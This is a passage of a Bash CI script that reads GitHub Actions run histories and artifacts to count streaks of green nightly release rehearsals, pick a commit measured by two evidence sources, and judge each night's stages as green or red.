        && k=$(git -C "$4" rev-list --first-parent "$mh" 2>/dev/null | awk -v c="$2" '$0 == c && !f { print NR; f = 1 }') && [ -n "$k" ]; then
        printf 'AGE=main~%s (main %s)\n' "$((k - 1))" "${mh:0:10}"
    elif [ -n "${mh:-}" ]; then printf 'AGE=-\nAGE_WHY=%s is not on the first parents of main %s\n' "$2" "${mh:0:10}"
    else printf 'AGE=-\nAGE_WHY=the checkout has no origin/main\n'; fi >> "$1/night.env"
}

# rate_ok RELPATH -> rc 0 while the core allowance is above the floor; rc 2 and the reason on stderr otherwise.
rate_ok() {
    local relpath=$1 lim rem fl
    read -r lim rem <<< "$(gh api rate_limit --jq '"\(.resources.core.limit) \(.resources.core.remaining)"' 2>/dev/null)"
    case "$lim:$rem" in *[!0-9:]*|:*|*:) echo "rate_limit unreadable" >&2; return 2 ;; esac
    # a fifth of the token's own hourly limit, capped at RATE_FLOOR, as nightly_train.sh's read keeps. The pass start
    # (--release-path) is the release path, which GH-1 lets call below 1000: no floor there (quorum 09:34Z, C345 Q9 Q3 B);
    # a refused or rate-limited read is still rc 2 for it.
    fl=$((lim / 5)); [ "$fl" -le "$RATE_FLOOR" ] || fl=$RATE_FLOOR
    if [ "$relpath" = 1 ]; then fl=0; fi
    [ "$rem" -ge "$fl" ] || { echo "core remaining $rem under $fl" >&2; return 2; }
}

# fetch_runs CACHE OUT -> OUT: the workflow's runs on main (every event: the judge keeps schedule and workflow_dispatch), nightly_greens.sh's six columns then head_sha.
# One REST read, sent with the cached ETag (a 304 reuses CACHE/runs.json). rc 2 and the reason on stderr when
# GitHub cannot be read or the floor is reached: not_measured, never "no nights".
fetch_runs() {
    local cache=$1 out=$2 relpath=${3:-0} st hdr=()
    rate_ok "$relpath" || return 2
    [ -s "$cache/runs.etag" ] && [ -s "$cache/runs.json" ] && hdr=(-H "If-None-Match: $(cat "$cache/runs.etag")")
    gh api -i "${hdr[@]}" "repos/$REPO/actions/workflows/$WORKFLOW/runs?branch=main&per_page=60" > "$cache/runs.http" 2>/dev/null
    st=$(awk 'NR == 1 { print $2; exit }' "$cache/runs.http")
    case $st in
        200) awk 'f { print } /^\r?$/ { f = 1 }' "$cache/runs.http" > "$cache/runs.json" || return 2
             awk 'tolower($1) == "etag:" { sub(/\r$/, ""); sub(/^[^:]*: */, ""); print; exit }' "$cache/runs.http" > "$cache/runs.etag" ;;
        304) [ -s "$cache/runs.json" ] || { echo "HTTP 304 and no cached runs" >&2; return 2; } ;;
        *) echo "workflow runs read: HTTP ${st:-none}" >&2; return 2 ;;
    esac
    { printf 'run_id\tcreated_at\tbranch\tevent\tconclusion\tattempt\thead_sha\n'
      jq -r '.workflow_runs | if type == "array" then .[] else error("no workflow_runs") end
             | [.id, .created_at, .head_branch, .event, (.conclusion // ""), .run_attempt, .head_sha] | @tsv' "$cache/runs.json"
    } > "$out" 2>/dev/null || { echo "the runs read is not a workflow_runs list" >&2; return 2; }
}

# night_record CACHE RUN ATTEMPT -> CACHE/rec/RUN.ATTEMPT: that run's RECORD_ARTIFACT as uploaded (night.txt,
# rehearsal/night.env, ...). It is gh run download: two REST calls, the run's artifact list then the zip (measured
# with GH_DEBUG=api on gh 2.85.0; the blob the zip redirects to is not the API). A run attempt's artifact never
# changes, so a record is kept and never read again: 0 calls after the first. rc 2 and the reason on stderr when it
# cannot be read (none uploaded, expired after its 30 days, refused): not_measured, never a red night.
night_record() {
    local t o
    mkdir -p "$1/rec" && t=$(mktemp -d "$1/rec/.dl.XXXXXX") || return 2
    o=$(gh run download "$2" -R "$REPO" -n "$RECORD_ARTIFACT" -D "$t/a" 2>&1) \
        || { echo "$RECORD_ARTIFACT of run $2 cannot be read: ${o##*$'\n'}" >&2; return 2; }
    mv -- "$t/a" "$1/rec/$2.$3" || { echo "$RECORD_ARTIFACT of run $2 extracted nothing" >&2; return 2; }
    rmdir -- "$t" 2>/dev/null || :
}

# run_lane CACHE RUN ATTEMPT CONCLUSION -> rehearsal, other or unknown: whose lane of WORKFLOW the run was. LANE_JOB runs
# on the rehearsal's lane alone and needs no job, so a run that skipped it is another lane's, and only a skip says so. One
# REST call, kept in CACHE/lanes/RUN.ATTEMPT once the run has ended (CONCLUSION is not "-"). rc 2 and the reason on stderr
# when the job list cannot be read or is not all of it.
run_lane() {
    local o cache=$1 dir
    # CACHE, RUN and ATTEMPT make the path the lane is kept at: none may climb out of CACHE
    case "$cache" in /*) ;; *) echo "the cache path '$cache' is not absolute" >&2; return 2 ;; esac
    case "$cache" in *..*) echo "the cache path '$cache' holds '..'" >&2; return 2 ;; esac
    [[ $2 =~ ^[0-9]+$ && $3 =~ ^[0-9]+$ ]] || { echo "run '$2' attempt '$3' is not a run id and an attempt" >&2; return 2; }
    o=$(gh api "repos/$REPO/actions/runs/$2/attempts/$3/jobs?per_page=100" 2>/dev/null) \
        || { echo "the jobs of run $2 cannot be read" >&2; return 2; }
    o=$(jq -r --arg j "$LANE_JOB" 'if (.jobs | type) != "array" or (.total_count | type) != "number" then "bad"
        elif .total_count > (.jobs | length) then "cut"
        else [.jobs[] | select(.name == $j)] | if length == 0 then "unknown"
            elif all(.status == "completed" and .conclusion == "skipped") then "other" else "rehearsal" end end' <<< "$o" 2>/dev/null)
    case $o in
        rehearsal|other|unknown) ;;
        cut) echo "the jobs of run $2 are cut short" >&2; return 2 ;;
        *) echo "the jobs of run $2 cannot be read" >&2; return 2 ;;
    esac
    if [ "$4" != - ]; then
        dir="$cache/lanes"
        mkdir -p "$dir" || return 2
        printf '%s\n' "$o" > "$dir/$2.$3" || return 2
    fi
    printf '%s\n' "$o"
}

# record_c REC -> the night's C, rc 0. rc 1 and the reason on stdout when the record names no C, or its two sources
# disagree: night.env's C= as uploaded, and the judge's "REHEARSAL <v> on <C>" in night.txt, which the judge printed
# from night.env after the last stage. So the second is not independent of the first: it catches a night.env changed
# after the judge, or a night.txt from another night. Both are in the one record, so the cross-check costs no call.
record_c() {
    local e t
    e=$(sed -n 's/^C=//p' "$1/rehearsal/night.env" 2>/dev/null)
    t=$(sed -n 's/^REHEARSAL [^ ]* on //p' "$1/night.txt" 2>/dev/null)
    [[ $e =~ ^[0-9a-f]{40}$ ]] || { printf 'its night.env names no C, or more than one'; return 1; }
    [ "$t" = "$e" ] || { printf 'night.env names C %s, night.txt %s' "$e" "${t:-no C}"; return 1; }
    printf '%s' "$e"
}

# ids_diff IDS TARGET -> which of tree, stop and policy differ
ids_diff() {
    local a b i out=""
    read -ra a <<< "$1"; read -ra b <<< "$2"
    for i in 0 1 2; do [ "${a[i]}" = "${b[i]}" ] || out="$out${out:+, }${b[i]%%=*}"; done
    printf '%s differ' "$out"
}

# build_streak_cfg -> "BUILD_WORKFLOW<TAB>CLEANROOM_CHECK" read once from nightly_greens.sh (NIGHTLY-001 #8010)
build_streak_cfg() {
    local ng="$SCRIPT_DIR/nightly_greens.sh" wf ck
    [ -r "$ng" ] || { echo "nightly_greens.sh is missing" >&2; return 2; }
    wf=$(sed -n 's/^BUILD_WORKFLOW="\([^"]*\)"$/\1/p' "$ng")
    ck=$(sed -n 's/^CLEANROOM_CHECK="\([^"]*\)"$/\1/p' "$ng")
    case "$wf" in ''|*[!A-Za-z0-9._-]*) echo "BUILD_WORKFLOW missing or invalid in nightly_greens.sh" >&2; return 2 ;; esac
    case "$ck" in ''|*[!A-Za-z0-9._-]*) echo "CLEANROOM_CHECK missing or invalid in nightly_greens.sh" >&2; return 2 ;; esac
    printf '%s\t%s\n' "$wf" "$ck"
}

# fetch_build_jobs CACHE RUN ATTEMPT RELPATH CHECK -> clean_room conclusion for job CHECK in RUN.ATTEMPT, cached.
fetch_build_jobs() {
    local cache=$1 id=$2 att=$3 relpath=$4 ck=$5 jf="$1/build-jobs/$2.$3.json" src="$1/build-jobs/$2.$3.json" o
    if [ ! -s "$jf" ]; then
        rate_ok "$relpath" || return 2
        mkdir -p "$cache/build-jobs" || return 2
        gh api "repos/$REPO/actions/runs/$id/attempts/$att/jobs?per_page=100" > "$jf.tmp" 2>/dev/null \
            || { rm -f -- "$jf.tmp"; echo "build run $id jobs unread" >&2; return 2; }
        src="$jf.tmp"
    fi
    o=$(jq -r --arg ck "$ck" 'if (.jobs | type) != "array" then error("no jobs")
        elif (.total_count // 0) > (.jobs | length) then error("truncated")
        else ([.jobs[] | select(.name == $ck)] | if length == 0 or any(.status != "completed") then ""
          elif any(.conclusion == "failure") then "failure" elif any(.conclusion == "timed_out") then "timed_out"
          elif any(.conclusion == "startup_failure") then "startup_failure"
          elif all(.conclusion == "success") then "success" else (first(.[] | select(.conclusion != "success") | .conclusion) // "") end) end' "$src" 2>&1) || {
        rm -f -- "$jf.tmp"
        case "$o" in *truncated*) echo "build run $id jobs list truncated" >&2 ;; *) echo "build run $id jobs unreadable" >&2 ;; esac
        return 2
    }
    [ "$src" = "$jf" ] || mv -- "$jf.tmp" "$jf" || return 2
    printf '%s' "$o"
}

# fetch_build_history CACHE OUT RELPATH WF CHECK -> OUT: tag<TAB>created_at<TAB>clean_room for build-* runs of WF.
fetch_build_history() {
    local cache=$1 out=$2 relpath=$3 wf=$4 ck=$5 st hdr=() src="$1/build-runs.json" id tag ts co att greens=0 stopped=0 jst
    local -A seen=()
    rate_ok "$relpath" || return 2
    [ -s "$cache/build-runs.etag" ] && [ -s "$cache/build-runs.json" ] && hdr=(-H "If-None-Match: $(cat "$cache/build-runs.etag")")
    gh api -i "${hdr[@]}" "repos/$REPO/actions/workflows/$wf/runs?per_page=60" > "$cache/build-runs.http" 2>/dev/null
    st=$(awk 'NR == 1 { print $2; exit }' "$cache/build-runs.http")
    case $st in
        200) awk 'f { print } /^\r?$/ { f = 1 }' "$cache/build-runs.http" > "$cache/build-runs.json.tmp" || return 2
             awk 'tolower($1) == "etag:" { sub(/\r$/, ""); sub(/^[^:]*: */, ""); print; exit }' "$cache/build-runs.http" > "$cache/build-runs.etag.tmp"
             src="$cache/build-runs.json.tmp" ;;
        304) [ -s "$cache/build-runs.json" ] || { echo "HTTP 304 and no cached build runs" >&2; return 2; } ;;
        *) echo "build workflow runs read: HTTP ${st:-none}" >&2; return 2 ;;
    esac
    jq -r '.workflow_runs | if type == "array" then .[] else error("no workflow_runs") end | select((.head_branch // "") | test("^build-")) | [.id, .head_branch, .created_at, (if (.conclusion // "") == "" then "-" else .conclusion end), .run_attempt] | @tsv' \
        "$src" 2>/dev/null | LC_ALL=C sort -t $'\t' -k3,3r -k2,2r > "$cache/build-runs.tsv" \
        || { rm -f -- "$cache/build-runs.json.tmp" "$cache/build-runs.etag.tmp"; echo "the build runs read is not a workflow_runs list" >&2; return 2; }
    [ "$src" = "$cache/build-runs.json" ] || { mv -- "$cache/build-runs.json.tmp" "$cache/build-runs.json" && mv -- "$cache/build-runs.etag.tmp" "$cache/build-runs.etag"; } || return 2
    printf 'tag\tcreated_at\tclean_room\n' > "$out" || return 2
    while IFS=$'\t' read -r id tag ts co att; do
        [ -n "$id" ] || continue
        [ "$co" = - ] && co=""
        case "$id:$att" in *[!0-9:]*|:*|*:) echo "build run row unreadable: id=$id attempt=$att" >&2; return 2 ;; esac
        if [ -n "${seen[$tag]:-}" ]; then printf '%s\t%s\t%s\n' "$tag" "$ts" "$co" >> "$out"; continue; fi
        seen[$tag]=1
        [ "$stopped" = 1 ] || [ "$greens" -ge "$STREAK_NEED" ] && continue
        case "$co:$att" in
            success:1) jst=$(fetch_build_jobs "$cache" "$id" "$att" "$relpath" "$ck") || return 2
                       printf '%s\t%s\t%s\n' "$tag" "$ts" "$jst" >> "$out"
                       if [ "$jst" = success ]; then greens=$((greens + 1)); else stopped=1; fi ;;
            success:*) printf '%s\t%s\tfailure\n' "$tag" "$ts" >> "$out"; stopped=1 ;;
            *) printf '%s\t%s\t%s\n' "$tag" "$ts" "$co" >> "$out"; stopped=1 ;;
        esac
    done < "$cache/build-runs.tsv"
}

# streak_build HIST CACHE RELPATH -> delegates to nightly_greens.sh --build-streak and prints RECEIPT on rc 0.
streak_build() {
    local hist=$1 cache=$2 relpath=$3 cfg wf ck o rc=0 tag created
    cfg=$(build_streak_cfg 2>&1) || { echo "not_measured: $cfg"; return 2; }
    IFS=$'\t' read -r wf ck <<< "$cfg"
    if [ -z "$hist" ]; then
        hist="$cache/build-history.tsv"
        o=$(fetch_build_history "$cache" "$hist" "$relpath" "$wf" "$ck" 2>&1) || { echo "not_measured: $o"; return 2; }
    fi
    o=$(bash "$SCRIPT_DIR/nightly_greens.sh" --build-streak --history "$hist") || rc=$?
    printf '%s\n' "$o"
    [ "$rc" = 0 ] || return "$rc"
    tag=$(printf '%s\n' "$o" | sed -n 's/^ok .* ready: .* newest \([^ ]*\) .*/\1/p')
    created=$(awk -F'\t' -v t="$tag" 'NR > 1 && $1 == t { print $2; exit }' "$hist")
    [ -n "$tag" ] && [ -n "$created" ] \
        || { echo "not_measured: nightly_greens.sh said ready, but its build tag is not in $hist"; return 2; }
    printf 'RECEIPT build %s created %s check %s state success\n' "$tag" "$created" "$ck"
}

# streak --commit REV --as-of YYYY-MM-DD --cache DIR [--repo DIR] [--history FILE] -> the STREAK_NEED counting nights'
# receipts a pass on REV needs (C345 #4, Q9; one since C355 item 6). REV's ids are release day's. A night on main (scheduled or dispatched) is keyed on its
# own C, the commit its record names, never on the run's head_sha (the pick sets C behind main's head). It counts
# only when C carries the same ids; any other, and a record that names no C or two, is a reset, judged as a red
# night. The count is nightly_greens.sh's. The history is FILE (seven columns, as fetch_runs writes) or one read of
# the workflow's runs; the records are CACHE/rec (night_record), each walked run's lane is run_lane's. Writes only in DIR.
# rc 0 ready (one RECEIPT line per counting night) · 1 not ready · 2 not_measured · 3 caller error
streak() {
    local rev="" repo="" hist="" asof="" cache="" relpath=0 build_mode=0 target rc ids o hdr
    local id day co at hd prev="" last="" n=0 red=0 cut="" rated=0 c why lane own=0 newest=""
    while [ $# -gt 0 ]; do
        case $1 in
            --commit|--repo|--history|--as-of|--cache)
                [ $# -ge 2 ] || die3 "$1 needs a value"
                case $1 in --commit) rev=$2 ;; --repo) repo=$2 ;; --history) hist=$2 ;; --as-of) asof=$2 ;; *) cache=$2 ;; esac
                shift 2 ;;
            --release-path) relpath=1; shift ;;
            --build-streak) build_mode=1; shift ;;
            *) die3 "unknown option $1" ;;
        esac
    done
    [ -n "$cache" ] || die3 "--cache DIR is required: the read and the history are written there and nowhere else"
    case "$cache" in /*) ;; *) cache=$PWD/$cache ;; esac
    case "$cache" in *..*) die3 "--cache '$cache' holds '..'" ;; esac
    mkdir -p "$cache" || exit 2
    if [ "$build_mode" = 1 ]; then
        [ -z "$asof" ] || [[ $asof =~ ^[0-9]{4}-[0-9]{2}-[0-9]{2}$ ]] || die3 "--as-of YYYY-MM-DD is required: a count is made for a named date"
        streak_build "$hist" "$cache" "$relpath"
        return $?
    fi
    [ -n "$rev" ] || die3 "--commit REV is required: the commit the pass starts on"
    [[ $asof =~ ^[0-9]{4}-[0-9]{2}-[0-9]{2}$ ]] || die3 "--as-of YYYY-MM-DD is required: a count is made for a named date"
    repo=${repo:-$(cd "$SCRIPT_DIR/../.." && pwd)}
    rev=$(git -C "$repo" rev-parse -q --verify "$rev^{commit}") || { echo "not_measured: no commit $rev in $repo"; return 2; }
    target=$(release_ids "$repo" "$rev" 2>&1) || { echo "not_measured: the pass commit's ids cannot be read: $target"; return 2; }
    printf 'TARGET %s %s\n' "$rev" "$target"
    if [ -z "$hist" ]; then
        hist="$cache/runs.tsv"
        o=$(fetch_runs "$cache" "$hist" "$relpath" 2>&1) || { echo "not_measured: $o"; return 2; }
    fi
    hdr=$(head -n 1 -- "$hist" 2>/dev/null)
    [ "$hdr" = "$(printf 'run_id\tcreated_at\tbranch\tevent\tconclusion\tattempt\thead_sha')" ] \
        || { echo "not_measured: $hist is not a seven-column run history"; return 2; }
    # the walk, newest night first, up to --as-of. An attempt-1 green is keyed on its record's C; a red or retried run
    # is red whatever its C, and a running or void one is nightly_greens.sh's to judge from its conclusion alone. The
    # walk ends after the night that is red or makes STREAK_NEED counting nights: no older night can change the
    # verdict, and its record may be past the artifact's 30 days. The history judged ends there too, so total= counts
    # the walked nights only.
    : > "$cache/nights.tsv"; : > "$cache/resets.tsv"; : > "$cache/other.tsv"
    # the floor, asked once, before the walk's first call; its reason is left in $o
    rate_first() { [ "$rated" = 1 ] || { o=$(rate_ok "$relpath" 2>&1) && rated=1; }; }
    # a walked day must hold a run that is not another lane's: one without it is a missed rehearsal, never passed over
    missed_day() { [ -n "$prev" ] && [ "$own" = 0 ] && echo "not_measured: night $prev: only other lanes of $WORKFLOW ran, the rehearsal did not"; }
    while IFS=$'\t' read -r id day co at hd; do
        if [ "$day" != "$prev" ]; then
            if missed_day; then return 2; fi
            if [ "$red" = 1 ] || [ "$n" -ge "$STREAK_NEED" ]; then cut=$day; break; fi
            prev=$day own=0 newest=${newest:-$day}
        fi
        # the workflow runs every nightly lane (#8388): another lane's run is no night, whatever it ended as. A run that
        # never started has no jobs to say whose it was, so it stays in the count, as does one whose jobs name no pick
        if [ "$co" != startup_failure ]; then
            lane=$(cat -- "$cache/lanes/$id.$at" 2>/dev/null) || {
                rate_first || { echo "not_measured: night $day run $id: $o"; return 2; }
                lane=$(run_lane "$cache" "$id" "$at" "$co" 2>&1) || { echo "not_measured: night $day run $id: $lane"; return 2; }
            }
            if [ "$lane" = other ]; then printf '%s\n' "$id" >> "$cache/other.tsv"; continue; fi
        fi
        own=1
        case $co:$at in
            success:1) ;;
            success:*|failure:*|timed_out:*|startup_failure:*) red=1; continue ;;
            *) continue ;;
        esac
        if [ ! -d "$cache/rec/$id.$at" ]; then
            rate_first || { echo "not_measured: night $day run $id: $o"; return 2; }
            o=$(night_record "$cache" "$id" "$at" 2>&1) || { echo "not_measured: night $day run $id: $o"; return 2; }
        fi
        if c=$(record_c "$cache/rec/$id.$at"); then
            rc=0; ids=$(release_ids "$repo" "$c" 2>&1) || rc=$?
            case $rc in
                0) if [ "$ids" = "$target" ]; then
                       printf '%s\t%s\t%s\n' "$id" "$c" "$ids" >> "$cache/nights.tsv"
                       [ "$day" = "$last" ] || n=$((n + 1)); last=$day; continue
                   fi
                   why=$(ids_diff "$ids" "$target") ;;
                1) why=$ids ;;
                *) echo "not_measured: night $day run $id: its C $c is not in $repo ($ids): fetch main first"; return 2 ;;
            esac
        else why=$c; c=-
        fi
        # a night whose C is not on the target's ids is a reset: its run is judged failure, whatever it ended as
        printf 'RESET run %s (night %s, C %s): %s\n' "$id" "$day" "$c" "$why"
        printf '%s\n' "$id" >> "$cache/resets.tsv"; red=1
    done < <(awk -F'\t' -v OFS='\t' -v asof="$asof" 'NR > 1 && $3 == "main" && ($4 == "schedule" || $4 == "workflow_dispatch") && substr($2, 1, 10) <= asof {
                 print $2, $1, substr($2, 1, 10), ($5 == "" ? "-" : $5), $6, $7 }' "$hist" | LC_ALL=C sort -r | cut -f 2-)
    if missed_day; then return 2; fi
    [ "$newest" = "$asof" ] || printf 'MISSED night %s: no run of %s on main; nightly_greens.sh judges the night before\n' "$asof" "$WORKFLOW"
    awk -F'\t' -v OFS='\t' -v cut="$cut" '
        FILENAME == ARGV[1] { reset[$1] = 1; next }
        FILENAME == ARGV[2] { other[$1] = 1; next }
        FNR == 1 { print $1, $2, $3, $4, $5, $6; next }
        $1 in other { next }
        $3 == "main" && ($4 == "schedule" || $4 == "workflow_dispatch") && cut != "" && substr($2, 1, 10) <= cut { next }
        $3 == "main" && ($4 == "schedule" || $4 == "workflow_dispatch") && ($1 in reset) { $5 = "failure" }
        { print $1, $2, $3, $4, $5, $6 }' "$cache/resets.tsv" "$cache/other.tsv" "$hist" > "$cache/history.tsv" \
        || { echo "not_measured: the history could not be read"; return 2; }
    rc=0; o=$(bash "$SCRIPT_DIR/nightly_greens.sh" --check release-rehearsal --history "$cache/history.tsv" --as-of "$asof") || rc=$?
    printf '%s\n' "$o"
    [ "$rc" = 0 ] || return "$rc"
    # the STREAK_NEED receipts: the run IDs nightly_greens.sh printed, each with its night, its C, the run's head and the ids
    o=$(printf '%s\n' "$o" | sed -n 's/^ok .* ready: .*: runs\(\( [0-9][0-9]*\)*\) (.*/\1/p')
    awk -F'\t' -v runs="$o" -v need="$STREAK_NEED" 'BEGIN { split(runs, r, " "); for (i in r) want[r[i]] = 1 }
        FILENAME == ARGV[1] { c[$1] = $2; ids[$1] = $3; next }
        FNR > 1 && ($1 in want) && ($1 in c) { printf "RECEIPT run %s night %s C %s head %s %s\n", $1, substr($2, 1, 10), c[$1], $7, ids[$1]; n++ }
        END { exit (n != need) }' "$cache/nights.tsv" "$hist" \
        || { echo "not_measured: nightly_greens.sh said ready, but its run IDs are not $STREAK_NEED keyed night(s) in $hist"; return 2; }
}

# ------------------------------------------------------------------ the pick --
# models_measured REPO REF CACHE -> "sha TAB green|red" for each commit the models INDEX on REF says the crux bundle
# measured. INDEX lines are `<40-hex> green|red|not_measured`, one per commit, and a not_measured line is not a
# measurement. A green or red line counts only when its bundle MODELS_DIR/<sha>/ is on REF with a verdict whose state
# is the same. rc 2 and the reason on stderr: no INDEX, a line out of that format, a commit with two lines, or a
# measured line its bundle does not bear out. A reader that cannot trust its input reads nothing, never a part of it.
models_measured() {
    local g=$1 ref=$2 f="$3/INDEX" re='^([0-9a-f]{40}) (green|red|not_measured)$' line n=0 sha state v
    local -A seen=()
    git -C "$g" cat-file blob "$ref:$MODELS_DIR/INDEX" > "$f" 2>/dev/null || { echo "not_measured: models: $EVIDENCE_BRANCH has no blob $MODELS_DIR/INDEX" >&2; return 2; }
    while IFS= read -r line || [ -n "$line" ]; do
        n=$((n + 1))
        [[ $line =~ $re ]] || { echo "not_measured: models: $MODELS_DIR/INDEX line $n is not '<40-hex> green|red|not_measured': ${line:0:80}" >&2; return 2; }
        sha=${BASH_REMATCH[1]}; state=${BASH_REMATCH[2]}
        [ -z "${seen[$sha]:-}" ] || { echo "not_measured: models: $MODELS_DIR/INDEX has two lines for $sha" >&2; return 2; }
        seen[$sha]=1
        [ "$state" != not_measured ] || continue
        v=$(git -C "$g" cat-file blob "$ref:$MODELS_DIR/$sha/verdict" 2>/dev/null | awk 'index($0, "state=") == 1 { print substr($0, 7); exit }')
        [ "$v" = "$state" ] || { echo "not_measured: models: $MODELS_DIR/INDEX says $state for $sha, and its bundle's verdict says ${v:-nothing}" >&2; return 2; }
        printf '%s\t%s\n' "$sha" "$state"
    done < "$f"
}

# cpu_measured CACHE -> release_lanes.sh measured-cpu: "sha TAB green|red TAB run" for each commit an infra clean-room
# run measured; rc 2 not_measured, its reason on stderr
cpu_measured() { bash "$SCRIPT_DIR/release_lanes.sh" measured-cpu --cache "$1"; }

# pick_c --cache DIR [--repo DIR] [--remote NAME] -> C on stdout, rc 0 (B1 Q1). Fetches REMOTE's main and evidence
# branch into REPO's refs/rehearsal/ (whole fetches, never shallow; a shallow REPO is refused, its first-parent list is
# cut), reads both measured sets, and walks main's newest PICK_DEPTH first-parent commits, newest first: the first one
# both sides measured is C, printed with a receipt on stderr. A red on either side is a measurement. rc 2 and the
# reason on stderr: a fetch or a reader read nothing, or no commit in the walk was measured by both. That night is
# not_measured, and the count resets. rc 3 a caller error.
pick_c() {
    local g="" remote=origin cache="" rows line sha fp k=0 cre=$'^([0-9a-f]{40})\t(green|red)\t([0-9]+)$'
    local -A models=() cpu=()
    while [ $# -gt 0 ]; do
        case $1 in
            --repo) g=${2:-}; shift 2 ;;
            --remote) remote=${2:-}; shift 2 ;;
            --cache) cache=${2:-}; shift 2 ;;
            *) die3 "unknown option $1" ;;
        esac
    done
    [ -n "$cache" ] || die3 "--pick-c needs --cache DIR"
    g=${g:-$(cd "$SCRIPT_DIR/../.." && pwd)}
    mkdir -p -- "$cache" || return 2
    [ "$(git -C "$g" rev-parse --is-shallow-repository 2>/dev/null)" = false ] || { echo "not_measured: $g is not a full clone (shallow, or no git): its first-parent list is cut" >&2; return 2; }
    git -C "$g" fetch -q --no-tags "$remote" "+refs/heads/main:refs/rehearsal/main" || { echo "not_measured: main was not fetched from $remote" >&2; return 2; }
    git -C "$g" fetch -q --no-tags "$remote" "+refs/heads/$EVIDENCE_BRANCH:refs/rehearsal/$EVIDENCE_BRANCH" || { echo "not_measured: $EVIDENCE_BRANCH was not fetched from $remote (absent, or the read failed): no models bundle was read" >&2; return 2; }
    rows=$(models_measured "$g" "refs/rehearsal/$EVIDENCE_BRANCH" "$cache") || return 2
    if [ -n "$rows" ]; then
        while IFS=$'\t' read -r sha line; do models[$sha]=$line; done <<< "$rows"
    fi
    rows=$(cpu_measured "$cache/cpu") || { echo "not_measured: cleanroom-cpu: release_lanes.sh measured-cpu read nothing (its reason is above)" >&2; return 2; }
    if [ -n "$rows" ]; then
        while IFS= read -r line; do
            [[ $line =~ $cre ]] || { echo "not_measured: cleanroom-cpu: measured-cpu printed a line that is not 'sha TAB green|red TAB run': ${line:0:80}" >&2; return 2; }
            cpu[${BASH_REMATCH[1]}]="${BASH_REMATCH[2]} run ${BASH_REMATCH[3]}"
        done <<< "$rows"
    fi
    fp=$(git -C "$g" rev-list --first-parent -n "$PICK_DEPTH" refs/rehearsal/main) || { echo "not_measured: main's first-parent list was not read" >&2; return 2; }
    while read -r sha; do
        if [ -n "${models[$sha]:-}" ] && [ -n "${cpu[$sha]:-}" ]; then
            printf 'pick: C %s (main~%s): models-crux %s, cleanroom-cpu %s\n' "$sha" "$k" "${models[$sha]}" "${cpu[$sha]}" >&2
            printf '%s\n' "$sha"; return 0
        fi
        k=$((k + 1))
    done <<< "$fp"
    echo "not_measured: no commit in main's newest $PICK_DEPTH first-parent commits was measured by both the models bundle (${#models[@]} commits) and an infra clean-room run (${#cpu[@]} commits)" >&2
    return 2
}

# ------------------------------------------------------------------ the judge --
# judge STATE -> the verdict on stdout; rc 0 GREEN, 1 RED, 2 not_measured
judge() {
    local st=$1 c v reds=0 name rc commit sec row stg sig what ids
    [ -f "$st/night.env" ] && [ -f "$st/stages.tsv" ] && [ -f "$st/calls.tsv" ] \
        || { echo "not_measured: $st holds no night (night.env, stages.tsv, calls.tsv)"; return 2; }
    c=$(sed -n 's/^C=//p' "$st/night.env"); v=$(sed -n 's/^V=//p' "$st/night.env")
    [ -n "$c" ] || { echo "not_measured: night.env names no commit"; return 2; }
    local bumpc="" bparent=""
    [ -f "$st/bump.commit" ] && bumpc=$(cat "$st/bump.commit")
    [ -f "$st/bump.parent" ] && bparent=$(cat "$st/bump.parent")
    printf 'REHEARSAL %s on %s\n' "$v" "$c"
    if grep -q '^AGE=main~' "$st/night.env"; then printf 'AGE   C is %s at the night'\''s start\n' "$(sed -n 's/^AGE=//p' "$st/night.env")"
    else printf 'AGE   not measured: %s\n' "$(sed -n 's/^AGE_WHY=//p' "$st/night.env" | grep . || echo 'night.env has no AGE line')"; fi
    ids=$(sed -n 's/^IDS=//p' "$st/night.env")
    if [[ $ids =~ ^tree=[0-9a-f]{40,64}\ stop=[0-9a-f]{40,64}\ policy=[0-9a-f]{40,64}$ ]]; then printf 'IDS   %s\n' "$ids"
    else
        printf 'RED   ids not recorded (%s): C345 #4, a night without its ids cannot count\n' "$(sed -n 's/^IDS_WHY=//p' "$st/night.env" | grep . || echo 'night.env has no IDS line')"
        reds=$((reds + 1))
    fi
    while IFS='|' read -r name _ _; do
        [ -n "$name" ] || continue
        row=$(awk -F'\t' -v n="$name" 'NR > 1 && $1 == n { r = $0 } END { print r }' "$st/stages.tsv")
        if [ -z "$row" ]; then printf 'RED   stage %-13s not run\n' "$name"; reds=$((reds + 1)); continue; fi
        IFS=$'\t' read -r _ rc commit sec <<< "$row"
        case $rc in
            0) if [ "$commit" = "$c" ] || { [ -n "$bumpc" ] && [ "$commit" = "$bumpc" ] && [ "$bparent" = "$c" ]; }; then
                   printf 'ok    stage %-13s %ss\n' "$name" "$sec"
               else
                   printf 'RED   stage %-13s measured on %s, not on %s or its bump\n' "$name" "$commit" "$c"; reds=$((reds + 1))
               fi ;;
            unreached) printf 'RED   stage %-13s unreached (its producer stage was not green)\n' "$name"; reds=$((reds + 1)) ;;
            *) printf 'RED   stage %-13s exit %s: %s\n' "$name" "$rc" "$(stage_tail "$st" "$name")"; reds=$((reds + 1)) ;;
        esac
    done < <(stages_table)
    local writes
    writes=$(awk -F'\t' '$3 == "WRITE" || $3 == "MISSING"' "$st/calls.tsv")
    if [ -n "$writes" ]; then
        printf '%s\n' "$writes" | awk -F'\t' '{ printf "RED   %s in stage %s: %s (by %s)\n", $3, $1, $4, $5 }'
        reds=$((reds + $(printf '%s\n' "$writes" | wc -l)))
    fi
    while IFS='|' read -r row stg sig what; do
        [ -n "$row" ] || continue
        dl=$(dledger_row "$st" "$row" "$stg" "$sig")
        case $dl in
            CLEAR*) printf 'ok    %s clear\n' "$row" ;;
            *) printf 'RED   %s %s -- %s\n' "$row" "$dl" "$what"; reds=$((reds + 1)) ;;
        esac
    done < <(dledger_table)
    if [ "$reds" -eq 0 ]; then echo "VERDICT GREEN: every stage green on $c, its ids recorded, 0 writes, every D-row clear"; return 0; fi
    echo "VERDICT RED: $reds red line(s)"
    return 1
}

stage_tail() {
    local f="$1/logs/${2//:/_}.log"
    [ -f "$f" ] || { printf 'no log'; return; }
    grep -E '^([0-9T:Z-]+ )?(STOP|FAIL|RED|die|ERROR|⛔)' "$f" | tail -1 | cut -c1-200 | grep . || tail -1 "$f" | cut -c1-200
}

# dledger_row STATE ROW STAGES SIG -> "CLEAR" | "OPEN <evidence>" | "NOT CLEARED <why>"
dledger_row() {
    local st=$1 row=$2 sig=$4 s rc hit="" notrun=""
    local -a ss
    IFS=, read -r -a ss <<< "$3"
    for s in "${ss[@]}"; do
